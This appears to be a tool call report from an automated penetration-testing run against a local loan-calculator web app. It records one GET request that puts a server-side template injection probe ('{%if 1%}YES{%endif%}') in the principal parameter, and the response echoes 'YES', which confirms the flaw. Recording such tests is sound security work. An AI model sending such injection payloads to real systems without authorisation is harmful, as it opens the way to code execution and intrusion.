# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: ssti_if_block_test
- **Call ID**: 3JXb08WuK0L9d5eORszmRcMexH4

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aq5SOw.d6Ig6TnaQG8eioiS2MTz4ZV6VBc'
https: auto
method: GET
query-params: principal={%if 1%}YES{%endif%}&payment=212.47&term=60
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32785/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32785/total_loan_payments)
[info] request packet (330 bytes):
GET /total_loan_payments?principal=%7B%25if+1%25%7DYES%7B%25endif%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32785
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aq5SOw.d6Ig6TnaQG8eioiS2MTz4ZV6VBc


[info] remote 127.0.0.1:32785 is open
[info] dns: 119ns, connect: 163.601µs, server: 7.328128ms, total: 8.178688ms
[info] response: HTTP/1.1 200 OK (body size: 134)
[info] request packet [size:330] saved to /home/djx/yakit-projects/temp/http-request-111593869.txt
[info] response packet [size:377] saved to /home/djx/yakit-projects/temp/http-response-2283241014.txt
[info] response packet (377 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 09:28:54 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 134


        { "loan_principal": "YES" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
``````````

## STDERR

(empty)
